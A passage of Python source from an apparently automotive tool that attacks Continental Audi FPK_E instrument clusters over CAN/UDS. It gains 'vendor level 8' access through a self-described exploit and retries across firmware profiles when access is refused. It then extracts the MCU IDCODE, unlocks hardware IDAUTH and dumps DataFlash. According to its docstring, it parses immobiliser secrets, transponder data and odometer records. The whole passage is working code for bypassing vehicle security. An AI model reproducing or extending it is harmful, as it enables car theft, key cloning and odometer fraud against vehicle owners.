        except RuntimeError as exc:
            last_exc = exc
            if attempt >= attempts:
                break
            reporter.can_log(
                tr(
                    "can.fpke.cluster_background_dataflash_eel_activity_during",
                    attempt=attempt,
                    attempts=attempts - 1,
                )
            )
            end_wait = time.monotonic() + retry_delay
            while time.monotonic() < end_wait:
                reporter.check_cancelled()
                time.sleep(min(0.05, max(0.01, end_wait - time.monotonic())))
    assert last_exc is not None
    raise RuntimeError(
        tr("can.fpke.failed_read_valid_extra_area_0xff300000_after", attempts=attempts, last_exc=last_exc)
    ) from last_exc


def _read_verified_dflash(
    link: FpkeCanLink,
    *,
    chunk_size: int = 500,
    use_stream: bool = False,
    label: str = "DataFlash",
    attempts: int = 3,
    retry_delay: float = 0.35,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read 64 KiB FPK_E DataFlash (`0xFF200000`), retrying if background `R_EEL_Handler` was mid-erase during the read."""
    raw = b""
    meta: dict[str, Any] = {}
    for attempt in range(1, max(1, attempts) + 1):
        reporter.check_cancelled()
        raw, meta = fpke_read_region_in_session(
            link,
            mode="direct",
            source=FPKE_DFLASH_ADDR,
            length=FPKE_DFLASH_SIZE,
            chunk_size=chunk_size,
            use_stream=use_stream,
            label=label,
            reporter=reporter,
        )
        if is_fpke_dflash(raw) or attempt >= attempts:
            if attempt > 1:
                meta["eel_contention_retries"] = attempt - 1
            return raw, meta
        reporter.can_log(
            tr(
                "can.fpke.cluster_background_eel_pool_update_during_dataflash",
                attempt=attempt,
                attempts=attempts - 1,
            )
        )
        end_wait = time.monotonic() + retry_delay
        while time.monotonic() < end_wait:
            reporter.check_cancelled()
            time.sleep(min(0.05, max(0.01, end_wait - time.monotonic())))
    return raw, meta


def _apply_dflash_hardware_blank_check(
    link: FpkeCanLink,
    dflash_raw: bytes,
    dflash_meta: dict[str, Any],
    *,
    cflash_bytes: bytes | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> bytes:
    """Clean erased RV40F DataFlash cells to deterministic `0xFF` using hardware FACI Blank-Check (`0x71`).

    Direct CPU reads of erased RV40F DataFlash words return floating-gate noise instead of `0xFF`. Flashing such a
    raw CPU dump with an external programmer programs noise into blank EEL cells and corrupts the EEL pool.
    Must be called while hardware `IDAUTH` is unlocked (`IDST == 0`).
    """
    dflash_clean, bc_mask = fpke_read_dflash_blank_checked(
        link,
        offset=0,
        length=FPKE_DFLASH_SIZE,
        cpu_dflash=dflash_raw,
        reporter=reporter,
    )

    # Guard against the rare race where background `R_EEL_Handler` programmed a new word in `VB_head` between the
    # initial CPU read and the FACI Blank-Check pass: re-read `VB_head` (2 KiB) and refresh it if any BCST=1 word moved.
    with contextlib.suppress(Exception):
        lay = fpke_eel_layout(cflash_bytes, dflash_clean)
        vb_sz = int(lay["vb"])
        n_vb = int(lay["n_vb"])
        blocks, _ = eel_parse_pool(lay, dflash_clean, bc_mask)
        active_nums = {b["vb"] for b in blocks if b["state"] == "active"}
        ring_start = 0
        if 0 in active_nums and (n_vb - 1) in active_nums and len(active_nums) < n_vb:
            ring_start = n_vb - 1
            while ((ring_start - 1) % n_vb) in active_nums:
                ring_start = (ring_start - 1) % n_vb
        active_sorted = sorted(
            (b for b in blocks if b["state"] == "active"),
            key=lambda blk: (blk["ec"] or 0, (blk["vb"] - ring_start) % n_vb),
        )
        if active_sorted:
            head_vb = int(active_sorted[-1]["vb"])
            head_off = int(lay["base"]) + head_vb * vb_sz
            head_after, _ = fpke_read_region_in_session(
                link,
                mode="direct",
                source=FPKE_DFLASH_ADDR + head_off,
                length=vb_sz,
                use_stream=False,
                label="DataFlash (head verify)",
                reporter=NULL_REPORTER,
            )
            head_changed = any(
                any(bc_mask[head_off + rel : head_off + rel + 4])
                and head_after[rel : rel + 4] != dflash_clean[head_off + rel : head_off + rel + 4]
                for rel in range(0, vb_sz, 4)
            )
            if head_changed:
                patched_full = bytearray(dflash_clean)
                patched_full[head_off : head_off + vb_sz] = head_after
                refreshed_slice, refreshed_mask = fpke_read_dflash_blank_checked(
                    link,
                    offset=head_off,
                    length=vb_sz,
                    cpu_dflash=bytes(patched_full),
                    reporter=reporter,
                )
                clean_mut = bytearray(dflash_clean)
                clean_mut[head_off : head_off + vb_sz] = refreshed_slice
                bc_mask[head_off : head_off + vb_sz] = refreshed_mask
                dflash_clean = bytes(clean_mut)
                dflash_meta["blank_check_head_refreshed"] = True

    total_words = FPKE_DFLASH_SIZE // 4
    blank_words = 0
    cleaned_noise_words = 0
    for pos in range(0, FPKE_DFLASH_SIZE, 4):
        if not any(bc_mask[pos : pos + 4]):
            blank_words += 1
            if dflash_raw[pos : pos + 4] != b"\xff\xff\xff\xff":
                cleaned_noise_words += 1

    dflash_meta["blank_checked"] = True
    dflash_meta["blank_check_method"] = "faci_0x71"
    dflash_meta["blank_words"] = blank_words
    dflash_meta["programmed_words"] = total_words - blank_words
    dflash_meta["cleaned_noise_words"] = cleaned_noise_words
    dflash_meta["sha256"] = hashlib.sha256(dflash_clean).hexdigest()
    reporter.can_log(
        tr(
            "can.fpke.hardware_faci_blank_check_0x71_completed_blank",
            blank_words=f'{blank_words:,}',
            total_words=f'{total_words:,}',
            cleaned_noise_words=f'{cleaned_noise_words:,}',
        )
    )
    reporter.info(
        tr(
            "can.fpke.dataflash_hardware_blank_check_verified_cleaned",
            cleaned_noise_words=f'{cleaned_noise_words:,}',
        )
    )
    return dflash_clean


def _probe_live_cflash_eel_layout(link: FpkeCanLink) -> dict[str, Any] | None:
    """Read the 24-byte FDL/EEL descriptor and `ID-L` table directly from live CodeFlash via `UDS 0x23`."""
    cand_offs: list[int] = []
    disc_off = getattr(link, "_discovered_eel_desc_off", None)
    if isinstance(disc_off, int) and 0 <= disc_off <= FPKE_CFLASH_SIZE - 0x18:
        cand_offs.append(disc_off)
    for k_off in (0x19F150, 0x1B87C0, 0x1B8990, 0x1EAB60):
        if k_off not in cand_offs:
            cand_offs.append(k_off)
    for known_off in cand_offs:
        with contextlib.suppress(Exception):
            desc = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR + known_off, 0x18, timeout=0.8)
            if len(desc) != 0x18 or desc[0x10:0x18] not in (FDL_POOL_MAGIC_120MHZ, FDL_POOL_MAGIC):
                continue
            vblk_blocks, threshold, idl, _ram, n_ids = struct.unpack_from("<HHIIH", desc, 0)
            _mhz, _fdl_blocks, eel_start, eel_blocks = struct.unpack_from("<HHHH", desc, 0x10)
            idl_off = idl & 0xFFFFFF
            if not (0 < vblk_blocks < 64 and 0 < n_ids < 512 and idl_off + 4 * n_ids <= FPKE_CFLASH_SIZE):
                continue
            total_idl = 4 * n_ids
            idl_buf = bytearray()
            for rel in range(0, total_idl, 480):
                part = fpke_read_memory_0x23(
                    link,
                    FPKE_CFLASH_ADDR + idl_off + rel,
                    min(480, total_idl - rel),
                    timeout=1.0,
                )
                idl_buf.extend(part)
            if len(idl_buf) == total_idl:
                ids = dict(struct.unpack_from("<HH", idl_buf, 4 * i) for i in range(n_ids))
                vb = vblk_blocks * 64
                layout_out: dict[str, Any] = {
                    "vb": vb,
                    "n_vb": (eel_blocks * 64) // vb,
                    "base": eel_start * 64,
                    "threshold": threshold,
                    "ids": ids,
                }
                if (_ram & 0xFFF00000) == 0xFED00000:
                    layout_out["eel_ram_base"] = int(_ram + 2 * n_ids)
                return layout_out
    return None


_RH850_FEE_TIMEOUT_EV_RE = re.compile(
    rb"\x20\x36(..)(?:\xb8\xff..|\xbf\xff..)(?:..){0,6}\x20\x3e(?:\xc8\x00|\xe8\x03)",
    re.DOTALL,
)
_RH850_FEE_MAIN_EV_RE = re.compile(
    rb"\x20\x36..\x00\x3a(?:\xb8\xff..|\xbf\xff..)\x20\x36(..)(?:\xb8\xff..|\xa8\xff..|\xbf\xff..)",
    re.DOTALL,
)


def _probe_live_cflash_fee_events(
    link: FpkeCanLink,
    *,
    reauth_fn: Callable[[], bool] | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, int | None]:
    """Scan live RH850 `.FEE_Text` via `UDS 0x23` to locate `TIMER[0]` EVHD Send Event (`<ev_fee_timeout>`), `<ev_fee_main>`, and `eel_ram_base`.

    Note: `2E FDF7 <u16>` calls `EVHD_vSendEvent(enSendEvent)` (valid `0x0001..0x0D24`), NOT `EVHD_boReadEvent(enReceiveEvent)`.
    Following `.FEE_Text`'s `jarl TIMER_vStart(0, 200|1000)` -> `TIMER_TABLE[0]` yields the exact Send Event ID
    (`0x0C3F` on 1703, `0x0C42` on 83A, exact live ID on 1691/4xxx) that sets Receive Event `0x0FFB`.
    """
    cached = getattr(link, "_fee_eel_live_meta", None)
    if isinstance(cached, dict) and cached.get("ev_fee_timeout") is not None:
        return dict(cached)

    out: dict[str, int | None] = {
        "ev_fee_timeout": None,
        "ev_fee_main": None,
        "eel_ram_base": None,
    }
    raw_bus = getattr(getattr(link, "bus", None), "_bus", None) or getattr(link, "bus", None)
    chunk_sz = 256 if getattr(raw_bus, "serialPortOrig", None) is not None else 500

    def _read_cf_slice(cf_off: int, length: int) -> bytes | None:
        buf = bytearray()
        for rel in range(0, length, chunk_sz):
            reporter.check_cancelled()
            sz = min(chunk_sz, length - rel)
            addr = FPKE_CFLASH_ADDR + cf_off + rel
            try:
                buf.extend(fpke_read_memory_0x23(link, addr, sz, timeout=0.8))
            except Exception:
                if reauth_fn is None or not reauth_fn():
                    return None
                try:
                    buf.extend(fpke_read_memory_0x23(link, addr, sz, timeout=0.8))
                except Exception:
                    return None
        return bytes(buf) if len(buf) == length else None

    # Scan outward in fast 1 KiB steps from typical `.FEE_Text` start (`0x14EC00`) and stop on the first match!
    step_sz = 0x0400
    scan_starts: list[int] = []
    for base_w, end_w in (
        (0x0014EC00, 0x00150800),
        (0x0014E000, 0x0014EC00),
        (0x00150800, 0x00152800),
        (0x00148000, 0x0014E000),
        (0x00152800, 0x00158000),
        (0x00138000, 0x00148000),
        (0x00158000, 0x00168000),
    ):
        scan_starts.extend(range(base_w, end_w, step_sz))

    first_match_off: int | None = None
    first_match_end: int | None = None
    for st_off in scan_starts:
        # 32-byte overlap so a match straddling a 1 KiB boundary is never missed
        rd_len = min(step_sz + 32, FPKE_CFLASH_SIZE - st_off)
        blob = _read_cf_slice(st_off, rd_len)
        if blob is None:
            continue
        m = _RH850_FEE_TIMEOUT_EV_RE.search(blob)
        if m is None:
            continue
        first_match_off = st_off + m.start()
        first_match_end = st_off + m.end()
        break

    if first_match_off is not None and first_match_end is not None:
        # 1. Resolve `TIMER_TABLE[0]` Send Event ID by following `jarl disp22, r31` right after `20 3e (c800|e803)`
        tail_ctx = _read_cf_slice(max(0, first_match_end - 4), 20)
        if tail_ctx is not None:
            base_tail = max(0, first_match_end - 4)
            for j_rel in range(0, len(tail_ctx) - 4, 2):
                hw0, hw1 = struct.unpack_from("<HH", tail_ctx, j_rel)
                if (hw0 & 0xFFC0) != 0xFF80:
                    continue
                disp22 = ((hw0 & 0x3F) << 16) | (hw1 & 0xFFFE)
                if disp22 & (1 << 21):
                    disp22 -= 1 << 22
                target_off = base_tail + j_rel + disp22
                if not (0x00020000 <= target_off <= FPKE_CFLASH_SIZE - 0x100):
                    continue
                fn_base = max(0, target_off - 0x100)
                fn_win = _read_cf_slice(fn_base, 0x200)
                if fn_win is None:
                    continue
                seen_ptrs: set[int] = set()
                for k_rel in range(0, len(fn_win) - 6, 2):
                    op = struct.unpack_from("<H", fn_win, k_rel)[0]
                    if (op & 0xFFE0) != 0x0620:
                        continue
                    val = struct.unpack_from("<I", fn_win, k_rel + 2)[0]
                    if val in seen_ptrs or not (0x00140000 <= val <= FPKE_CFLASH_SIZE - 16) or (val & 3) != 0:
                        continue
                    seen_ptrs.add(val)
                    t16 = _read_cf_slice(val, 16)
                    if t16 is None:
                        continue
                    ev0, z0, tick0, ev1, z1, tick1 = struct.unpack_from("<HHIHHI", t16, 0)
                    if z0 == 0 and z1 == 0 and tick0 == 1 and tick1 == 1 and 0x0001 <= ev0 <= 0x0D24 and 0x0001 <= ev1 <= 0x0D24:
                        out["ev_fee_timeout"] = int(ev0)
                        break
                if out["ev_fee_timeout"] is not None:
                    break

        # 2. Resolve live `&_EEL_Descriptor` (`eel_ram_base = idx_ram + 2 * n_ids`) loaded right before `first_match_off`
        pre_base = max(0, first_match_off - 0x80)
        pre_ctx = _read_cf_slice(pre_base, first_match_off - pre_base)
        if pre_ctx is not None:
            for k_rel in range(0, len(pre_ctx) - 6, 2):
                op = struct.unpack_from("<H", pre_ctx, k_rel)[0]
                if (op & 0xFFE0) != 0x0620:
                    continue
                val = struct.unpack_from("<I", pre_ctx, k_rel + 2)[0]
                if not (0x00140000 <= val <= FPKE_CFLASH_SIZE - 0x18):
                    continue
                desc = _read_cf_slice(val, 0x18)
                if desc is not None and desc[0x10:0x18] in (FDL_POOL_MAGIC_120MHZ, FDL_POOL_MAGIC):
                    _vblk, _thr, _idl, idx_ram, n_ids = struct.unpack_from("<HHIIH", desc, 0)
                    if 0 < n_ids < 512 and (idx_ram & 0xFFF00000) == 0xFED00000:
                        link._discovered_eel_desc_off = int(val)
                        out["eel_ram_base"] = int(idx_ram + 2 * n_ids)
                        break

        # 3. Resolve `<ev_fee_main>` Send Event ID (`<= 0x0D24`) near end of `.FEE_Text` (~+0x2C00..+0x3200 past first_match_off)
        main_base = min(FPKE_CFLASH_SIZE - 0x1000, first_match_off + 0x2600)
        main_win = _read_cf_slice(main_base, 0x1000)
        if main_win is not None:
            main_matches = [
                struct.unpack("<H", mm.group(1))[0]
                for mm in _RH850_FEE_MAIN_EV_RE.finditer(main_win)
                if 0x0001 <= struct.unpack("<H", mm.group(1))[0] <= 0x0D24
            ]
            if main_matches:
                out["ev_fee_main"] = int(main_matches[-1])

    if out["eel_ram_base"] is None:
        lay = _probe_live_cflash_eel_layout(link)
        if isinstance(lay, dict) and isinstance(lay.get("eel_ram_base"), int):
            out["eel_ram_base"] = int(lay["eel_ram_base"])

    ev_to_lbl = f"0x{out['ev_fee_timeout']:04X}" if out["ev_fee_timeout"] is not None else "none"
    ev_main_lbl = f"0x{out['ev_fee_main']:04X}" if out["ev_fee_main"] is not None else "none"
    eel_ram_lbl = f"0x{out['eel_ram_base']:08X}" if out["eel_ram_base"] is not None else "none"
    reporter.can_log(
        f"Live CodeFlash FEE scan: ev_timeout={ev_to_lbl}, ev_main={ev_main_lbl}, eel_ram={eel_ram_lbl}"
    )
    link._fee_eel_live_meta = dict(out)
    return out


def _fallback_profile_candidate_order(link: FpkeCanLink) -> list[str]:
    """Order unique profile candidates sensibly by brand and SW generation when live `F189` is missing or unverified."""
    pn = _clean_fpke_did_token(getattr(link, "_last_ident_pn", ""))
    live_sw = _clean_fpke_did_token(getattr(link, "_last_ident_sw", ""))
    if _is_audi_fpke_pn(pn):
        preferred: tuple[str, ...] = ("83a", "5400", "4320", "1701", "1703", "4197", "1651", "0640", "0510")
    elif live_sw.startswith(("4", "5", "6")):
        preferred = ("4197", "5400", "4320", "83a", "1703", "1701", "1651", "0640", "0510")
    else:
        preferred = ("1703", "4197", "4320", "1701", "1651", "0640", "0510", "5400", "83a")
    out = [p for p in preferred if p in FPKE_PROFILES]
    for p in FPKE_PROFILES:
        if p not in out:
            out.append(p)
    return out


def _ensure_session_with_profile_fallback(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    allow_fd11_recovery: bool = False,
    fd11_bundle: dict[str, Any] | None = None,
    needs_write: bool = True,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Establish diagnostic memory access, iterating SW profiles after stream rejection and falling back to FD11 recovery when requested."""
    user_explicit_prof = getattr(link, "_explicit_sw_profile", None)
    proven_stream_prof = getattr(link, "_verified_stream_profile", None)
    reload_burst = getattr(link, "_reload_gateway_burst", None)
    if user_explicit_prof is None and proven_stream_prof in FPKE_PROFILES:
        if (
            link.gateway_burst is not None
            and link.gateway_burst_profile != proven_stream_prof
            and callable(reload_burst)
        ):
            reload_burst(str(proven_stream_prof))
        link.sw_profile = str(proven_stream_prof)
        link._explicit_sw_profile = str(proven_stream_prof)
    elif (
        getattr(link, "sw_profile", None) is None
        and user_explicit_prof is None
        and getattr(link, "_fallback_sw_profile", None) is None
        and link.gateway_burst is None
    ):
        link.sw_profile = _fallback_profile_candidate_order(link)[0]
    try:
        info0 = fpke_ensure_level8(
            link,
            frame_delay=frame_delay,
            wake_seconds=wake_seconds,
            reporter=reporter,
        )
        if user_explicit_prof is None and proven_stream_prof is not None:
            link._explicit_sw_profile = None
        return info0
    except (RuntimeError, TimeoutError, UdsNegativeResponse) as first_err:
        if user_explicit_prof is None:
            link._explicit_sw_profile = None
        live_sw = _clean_fpke_did_token(getattr(link, "_last_ident_sw", ""))
        live_pn = _clean_fpke_did_token(getattr(link, "_last_ident_pn", ""))
        sup_now = fpke_support_info(f189=live_sw, f187=live_pn)
        sw_identified = bool(live_sw) and fpke_try_detect_sw_profile(f189=live_sw, f187=live_pn) is not None
        sw_verified = sw_identified and bool(sup_now.get("verified", False))
        stream_attempted = bool(getattr(first_err, "_level8_stream_attempted", False))
        last_err: BaseException = first_err
        if (
            isinstance(first_err, RuntimeError)
            and stream_attempted
            and user_explicit_prof is None
            and not sw_verified
            and not sup_now.get("non_continental")
            and not sup_now.get("fpk_basic_entry")
            and (link.gateway_burst is None or callable(reload_burst))
        ):
            bus_mod = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "")
            link_mod = str(getattr(getattr(link, "__class__", None), "__module__", "") or "")
            is_test_bus = bus_mod.startswith("test") or link_mod.startswith("test")
            cur_tried = str(getattr(link, "sw_profile", "") or _resolve_link_profile(link)["name"])
            tried_order: list[str] = list(getattr(first_err, "_tried_template_profiles", ())) or [cur_tried]
            tried: set[str] = set(tried_order) | {cur_tried}
            seen_sha: set[str] = set(getattr(first_err, "_tried_template_shas", ()))
            if cur_tried in FPKE_PROFILES:
                seen_sha.add(str(FPKE_PROFILES[cur_tried]["template_sha256"]))
            try:
                for cand_name in _fallback_profile_candidate_order(link):
                    cand_prof = FPKE_PROFILES[cand_name]
                    reporter.check_cancelled()
                    sha = str(cand_prof["template_sha256"])
                    if cand_name in tried or sha in seen_sha:
                        continue
                    tried.add(cand_name)
                    tried_order.append(cand_name)
                    seen_sha.add(sha)
                    if live_sw:
                        reporter.info(
                            tr(
                                "can.fpke.unverified_sw_trying_sw_profile_cand",
                                sw=live_sw,
                                cand_name=cand_name.upper(),
                            )
                        )
                    else:
                        reporter.info(
                            tr("can.fpke.missing_f189_identification_trying_sw_profile_cand", cand_name=cand_name)
                        )
                    if link.gateway_burst is not None and callable(reload_burst):
                        reload_burst(cand_name)
                    link._explicit_sw_profile = cand_name
                    link.sw_profile = cand_name
                    retry_wake = (
                        (min(2.0, max(1.5, wake_seconds)) if link.gateway_burst is not None else max(3.5, wake_seconds))
                        if wake_seconds > 0
                        else 0.0
                    )
                    retry_sleep = 0.0 if (is_test_bus and wake_seconds <= 0) else 1.0
                    try:
                        info = fpke_ensure_level8(
                            link,
                            frame_delay=frame_delay,
                            wake_seconds=retry_wake,
                            post_exploit_sleep=retry_sleep,
                            reporter=reporter,
                        )
                        link._verified_stream_profile = cand_name  # type: ignore[attr-defined]
                        _refine_link_profile_from_stack(link, force=True)
                        return info
                    except RuntimeError as exc:
                        last_err = exc
                        if not getattr(exc, "_level8_stream_attempted", False):
                            break
                        continue
            finally:
                link._explicit_sw_profile = None
            if (
                live_sw
                and len(tried_order) > 1
                and isinstance(last_err, RuntimeError)
                and isinstance(last_err.__cause__, UdsNegativeResponse)
                and last_err.__cause__.sid == 0x23
                and last_err.__cause__.nrc == 0x33
            ):
                pn_lbl = live_pn or "17"
                unit = tr("common.part_with_version", pn=pn_lbl, sw=live_sw)
                summary_err = RuntimeError(
                    tr(
                        "can.fpke.unverified_sw_level8_refused",
                        unit=unit,
                        prof_name=", ".join(p.upper() for p in tried_order),
                    )
                )
                summary_err.__cause__ = last_err.__cause__
                last_err = summary_err

        should_try_fd11 = (
            not sup_now.get("non_continental")
            and not sup_now.get("fpk_basic_entry")
            and (
                allow_fd11_recovery
                or fd11_bundle is not None
                or bool(getattr(link, "_eel_nvm_busy", False))
                or (not live_sw and bool(getattr(link, "_ident_probed", False)))
            )
        )
        if should_try_fd11:
            fd11_info = fpke_try_fd11_recovery(
                link,
                fd11_bundle=fd11_bundle,
                needs_write=needs_write,
                frame_delay=frame_delay,
                reporter=reporter,
            )
            if fd11_info is not None:
                return fd11_info
        if last_err is not first_err:
            raise last_err from first_err
        raise


def can_fpke_full_read(
    port: str,
    *,
    interface: str = "slcan",
    session_dir: Path | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    dflash_chunk: int = 500,
    use_stream: bool = False,
    blank_check_dflash: bool = True,
    read_uflash: bool = False,
    read_bflash: bool = False,
    read_cflash: bool = False,
    cflash_bytes: bytes | None = None,
    ident: list[dict[str, str]] | None = None,
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Complete single-session keyless read of Audi FPK_E SW 83A:

    1. Checks if vendor level 8 is already active on the open link; if not, establishes vendor level 8
       (automatically engaging the J533 transparent CAN RAM-bridge when `via_gateway=True` & `gateway_bridge=True`).
    2. Reads 256-byte Extra Area (`0xFF300000`) via `bflash` applet and validates security/OPBT0 words.
    3. Extracts candidate 16-byte `IDCODE` (`0xFF300050`), verifies it via hardware `IDAUTH` (`IDST 01 -> 00`),
       re-reads Extra Area with `IDAUTH` unlocked, and relocks `IDAUTH` with zeroes (`00 -> 01`).
    4. Reads full 64 KiB DataFlash (`0xFF200000..0xFF20FFFF`) and parses all EEL T01 secret structures
       (`FD11`, `K_c`, `IKA/CP`, `S0/S1`, transponders, coding, odometer).
    5. Optionally reads `UFlash` (32 KiB), `BFlash` (96 KiB), and/or `CFlash` (2 MiB) in the same session.
    6. Atomically writes `Dflash.bin`, `ExtraArea.bin`, `fpke_report.json`, and `fpke.can.log`.
       When `keep_open=True` (direct CAN), leaves the CAN connection and KL15 keepalive running for subsequent reads/procedures.
    """
    from contitool.can.workflows import default_session_dir

    verify_fpke_self_tests()
    out_dir = session_dir or default_session_dir(None, "fpke_read")
    out_dir.mkdir(parents=True, exist_ok=True)

    dflash_path = out_dir / "Dflash.bin"
    extra_path = out_dir / "ExtraArea.bin"
    report_path = out_dir / "fpke_report.json"
    can_log_path = out_dir / "fpke.can.log"

    total_steps = 4 + int(read_uflash) + int(read_bflash) + int(read_cflash)
    step_no = 1
    started = time.monotonic()

    eff_fallback_sw = fallback_sw_profile
    if eff_fallback_sw is None and ident:
        eff_fallback_sw = fpke_try_detect_sw_profile(ident)

    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        sw_profile=sw_profile,
        fallback_sw_profile=eff_fallback_sw,
        reporter=reporter,
    ) as (link, bridged):
        eff_stream = use_stream and (not via_gateway or bridged)
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        try:
            sup = _check_fpke_link_support(link, ident=ident, reporter=reporter)
            if sup.get("non_continental") or sup.get("fpk_basic_entry"):
                raise RuntimeError(
                    str(
                        sup.get("warning")
                        or tr("can.fpke.connected_instrument_cluster_not_continental_unit")
                    )
                )
            reporter.step(
                step_no,
                total_steps,
                tr("can.fpke.checking_level_8_can_access"),
            )
            exploit_info = _ensure_session_with_profile_fallback(
                link,
                frame_delay=frame_delay,
                wake_seconds=eff_wake,
                needs_write=False,
                reporter=reporter,
            )
            if not ident:
                sup = _check_fpke_link_support(link, reporter=reporter)

            step_no += 1
            reporter.step(
                step_no,
                total_steps,
                tr("can.fpke.reading_mcu_configuration_verifying_idcode"),
            )
            extra_bytes: bytes | None = None
            extra_read_meta: dict[str, Any] = {}
            extra_info: dict[str, Any] | None = None
            idauth_info: dict[str, Any] = {}
            idauth_unlocked = False
            try:
                try:
                    initial_extra, initial_extra_meta = _read_verified_extra_area(
                        link,
                        label="Extra Area (initial)",
                        reporter=reporter,
                    )
                    candidate_idcode = bytes(initial_extra[0x50:0x60])

                    idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
                    idst_after = fpke_idauth(link, candidate_idcode)
                    if idst_after != b"\x00\x00\x00\x00":
                        with contextlib.suppress(Exception):
                            fpke_idauth(link, b"\x00" * 16)
                        raise RuntimeError(f"Hardware IDAUTH rejected candidate IDCODE: IDST={idst_after.hex()}")
                    idauth_unlocked = True
                    try:
                        extra_bytes, extra_read_meta = _read_verified_extra_area(
                            link,
                            label="Extra Area",
                            reporter=reporter,
                        )
                    except RuntimeError:
                        # `initial_extra` already passed structural validation and hardware IDAUTH accepted its IDCODE
                        extra_bytes, extra_read_meta = initial_extra, dict(initial_extra_meta, fallback_to_initial=True)
                    validate_fpke_extra_area(extra_bytes)
                    atomic_write(extra_path, extra_bytes)
                    extra_info = analyze_fpke_extra_area(extra_bytes)
                    idauth_info = {
                        "candidate_idcode": candidate_idcode.hex(),
                        "accepted": True,
                        "idst_before": idst_before.hex(),
                        "idst_after_idcode": idst_after.hex(),
                        "idst_after_relock": "",
                    }
                    reporter.can_log(
                        tr(
                            "can.fpke.extra_area_read_verified_idcode_idcode_spaced",
                            idcode_spaced=extra_info['idcode_spaced'],
                            idst_before=idst_before.hex(),
                            idst_after=idst_after.hex(),
                        )
                    )
                    reporter.info(tr("can.fpke.mcu_configuration_read_idcode_verified"))
                except Exception as extra_exc:
                    if sup["verified"] and exploit_info.get("can_write_0x3d", True):
                        raise
                    idauth_info = {"accepted": False, "skipped": True, "error": str(extra_exc)}
                    reporter.warning(
                        tr("can.fpke.skipping_extra_area_unverified_software_version", extra_exc=extra_exc)
                    )
                    if fpke_check_level8(link) is None:
                        _ensure_session_with_profile_fallback(
                            link,
                            frame_delay=frame_delay,
                            wake_seconds=eff_wake,
                            reporter=reporter,
                        )

                step_no += 1
                reporter.step(
                    step_no,
                    total_steps,
                    (tr("can.fpke.reading_dataflash_64_kb_hardware_blank_check") if blank_check_dflash and idauth_unlocked else tr("can.fpke.reading_dataflash_64_kb")),
                )
                dflash_bytes, dflash_read_meta = _read_verified_dflash(
                    link,
                    chunk_size=dflash_chunk,
                    use_stream=eff_stream,
                    label="DataFlash",
                    reporter=reporter,
                )
                if blank_check_dflash and idauth_unlocked:
                    try:
                        dflash_bytes = _apply_dflash_hardware_blank_check(
                            link,
                            dflash_bytes,
                            dflash_read_meta,
                            cflash_bytes=cflash_bytes,
                            reporter=reporter,
                        )
                    except Exception as bc_exc:
                        if sup["verified"]:
                            raise
                        dflash_read_meta["blank_checked"] = False
                        dflash_read_meta["blank_check_error"] = str(bc_exc)
                        reporter.warning(
                            tr("can.fpke.hardware_dataflash_blank_check_failed_unverified_sw", bc_exc=bc_exc)
                        )
                        if fpke_check_level8(link) is None:
                            _ensure_session_with_profile_fallback(
                                link,
                                frame_delay=frame_delay,
                                wake_seconds=eff_wake,
                                reporter=reporter,
                            )
                else:
                    dflash_read_meta["blank_checked"] = False
                    if blank_check_dflash and not idauth_unlocked:
                        reporter.warning(
                            tr("can.fpke.hardware_dataflash_blank_check_skipped_idauth_not")
                        )
                atomic_write(dflash_path, dflash_bytes)
            finally:
                if idauth_unlocked:
                    idst_relock = b""
                    with contextlib.suppress(Exception):
                        idst_relock = fpke_idauth(link, b"\x00" * 16)
                    if idauth_info:
                        idauth_info["idst_after_relock"] = idst_relock.hex()

            opt_results: dict[str, Any] = {}
            if read_uflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("can.fpke.reading_uflash_32_kb"))
                uf_bytes, uf_meta = fpke_read_region_in_session(
                    link,
                    mode="uflash",
                    source=FPKE_UFLASH_ADDR,
                    length=FPKE_UFLASH_SIZE,
                    use_stream=eff_stream,
                    label="Uflash",
                    reporter=reporter,
                )
                uf_path = out_dir / "Uflash.bin"
                atomic_write(uf_path, uf_bytes)
                uf_meta["output"] = str(uf_path)
                opt_results["uflash"] = uf_meta

            if read_bflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("can.fpke.reading_bflash_96_kb"))
                bf_bytes, bf_meta = fpke_read_region_in_session(
                    link,
                    mode="bflash",
                    source=FPKE_BFLASH_ADDR,
                    length=FPKE_BFLASH_SIZE,
                    use_stream=eff_stream,
                    label="Bflash",
                    reporter=reporter,
                )
                bf_path = out_dir / "Bflash.bin"
                atomic_write(bf_path, bf_bytes)
                bf_meta["output"] = str(bf_path)
                opt_results["bflash"] = bf_meta

            if read_cflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("can.fpke.reading_codeflash_2_mb"))
                cf_bytes_read, cf_meta = fpke_read_region_in_session(
                    link,
                    mode="direct",
                    source=FPKE_CFLASH_ADDR,
                    length=FPKE_CFLASH_SIZE,
                    chunk_size=500,
                    use_stream=eff_stream,
                    label="CodeFlash",
                    reporter=reporter,
                )
                cf_path = out_dir / "Cflash.bin"
                atomic_write(cf_path, cf_bytes_read)
                cf_meta["output"] = str(cf_path)
                opt_results["cflash"] = cf_meta
                cflash_bytes = cf_bytes_read

            step_no += 1
            reporter.step(
                step_no,
                total_steps,
                tr("can.fpke.analyzing_dataflash_records"),
            )
            from contitool.core.fpke import extract_fpke_immo_passport

            secrets = analyze_fpke_dflash(dflash_bytes, cflash_bytes)
